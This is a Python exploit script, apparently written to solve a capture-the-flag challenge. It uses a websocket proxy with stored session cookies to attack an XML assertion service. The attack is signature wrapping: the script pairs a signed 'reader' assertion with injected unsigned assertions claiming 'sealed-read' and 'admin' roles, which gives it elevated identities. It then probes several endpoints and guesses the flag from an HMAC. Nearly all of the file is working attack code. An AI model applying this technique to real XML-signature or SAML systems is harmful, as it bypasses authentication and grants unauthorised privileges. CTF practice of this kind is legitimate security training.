import asyncio, http.cookiejar, json, os, sys
import websockets

PLATFORM = 'D:/buraq-ctf/_platform'
CJ_PATH = os.path.join(PLATFORM, 'cookies_m21.txt')
CF_PATH = os.path.join(PLATFORM, 'cf_cookies.json')

def get_cookies():
    cj = http.cookiejar.MozillaCookieJar(CJ_PATH)
    cj.load(ignore_discard=True, ignore_expires=True)
    if os.path.exists(CF_PATH):
        import requests as rq
        for c in json.load(open(CF_PATH)):
            cj.set_cookie(rq.cookies.create_cookie(c['name'], c['value'], domain=c['domain'], path=c['path'], secure=True))
    return '; '.join(f'{c.name}={c.value}' for c in cj)

ENTRY = sys.argv[1]

async def do_req(method, path, body=None):
    for attempt in range(5):
        try:
            url = f'wss://buraqctf.com/api/proxy/{ENTRY}'
            cookie = get_cookies()
            headers = {'Cookie': cookie, 'Origin': 'https://buraqctf.com', 'User-Agent': 'Mozilla/5.0'}
            async with websockets.connect(url, additional_headers=headers, max_size=None,
                                           ping_interval=None, close_timeout=5, open_timeout=15) as ws:
                if body is not None:
                    data = json.dumps(body)
                    raw = (f'{method} {path} HTTP/1.1\r\nHost: l\r\n'
                           f'Content-Type: application/json\r\n'
                           f'Content-Length: {len(data.encode("utf-8"))}\r\n'
                           f'Connection: close\r\n\r\n{data}')
                else:
                    raw = f'{method} {path} HTTP/1.1\r\nHost: l\r\nConnection: close\r\n\r\n'
                await ws.send(raw.encode('utf-8'))
                resp = b''
                try:
                    async for msg in ws:
                        resp += msg if isinstance(msg, bytes) else msg.encode()
                except:
                    pass
                s = resp.decode('utf-8', errors='replace')
                if '\r\n\r\n' in s:
                    h, b = s.split('\r\n\r\n', 1)
                    return int(h.split(' ', 2)[1]), b
                if s:
                    return 0, s
                raise Exception("empty")
        except Exception as e:
            if attempt < 4:
                await asyncio.sleep(2)
            else:
                return -1, str(e)

async def main():
    # Get assertion
    s, b = await do_req('POST', '/assertion', {})
    xml = json.loads(b)['xml']
    import xml.etree.ElementTree as ET
    root = ET.fromstring(xml)
    aid = root.find('Assertion').get('Id')
    sig = root.find('Signature').text
    
    ns = 'urn:archive:entitlements'
    
    # Create sealed-read identity token
    sealed_xml = (f'<Envelope><Assertion Id="{aid}"><Role>reader</Role></Assertion>'
                  f'<Signature Reference="#{aid}">{sig}</Signature>'
                  f'<Assertion><Role>sealed-read</Role></Assertion></Envelope>')
    
    await asyncio.sleep(0.5)
    s, b = await do_req('POST', '/verify', {'xml': sealed_xml})
    sealed_id = json.loads(b)['identity']
    print(f'Sealed-read identity: {sealed_id}')
    
    # Try /entitle with sealed-read identity
    ent_xml = f'<Rights xmlns="{ns}"><Right>sealed-read</Right></Rights>'
    
    await asyncio.sleep(0.5)
    s, b = await do_req('POST', '/entitle', {'identity': sealed_id, 'xml': ent_xml})
    print(f'Entitle sealed-read: [{s}] {b}')
    
    # Try /recover with sealed-read identity
    await asyncio.sleep(0.5)
    s, b = await do_req('POST', '/recover', {'entitlement': sealed_id})
    print(f'Recover sealed-read: [{s}] {b}')
    
    # Maybe the flag comes from a DIFFERENT response field?
    # Try GET /assertion
    await asyncio.sleep(0.5)
    s, b = await do_req('GET', '/assertion')
    print(f'GET /assertion: [{s}] {b}')
    
    # Try GET /verify  
    await asyncio.sleep(0.5)
    s, b = await do_req('GET', '/verify')
    print(f'GET /verify: [{s}] {b}')
    
    # Try POST /flag
    await asyncio.sleep(0.5)
    s, b = await do_req('POST', '/flag', {'identity': sealed_id})
    print(f'POST /flag: [{s}] {b}')
    
    # Maybe the whole thing is about the HMAC value being the flag
    # Let me get admin identity
    admin_xml = (f'<Envelope><Assertion Id="{aid}"><Role>reader</Role></Assertion>'
                 f'<Signature Reference="#{aid}">{sig}</Signature>'
                 f'<Assertion><Role>admin</Role></Assertion></Envelope>')
    await asyncio.sleep(0.5)
    s, b = await do_req('POST', '/verify', {'xml': admin_xml})
    admin_id = json.loads(b)['identity']
    admin_hmac = admin_id.split('.')[1].upper()
    print(f'\nAdmin identity HMAC: {admin_hmac}')
    print(f'Possible flag: PCC{{{admin_hmac}}}')
    
    # Try submitting as a flag via /recover
    await asyncio.sleep(0.5)
    s, b = await do_req('POST', '/recover', {'flag': f'PCC{{{admin_hmac}}}'})
    print(f'Recover with flag: [{s}] {b}')

asyncio.run(main())
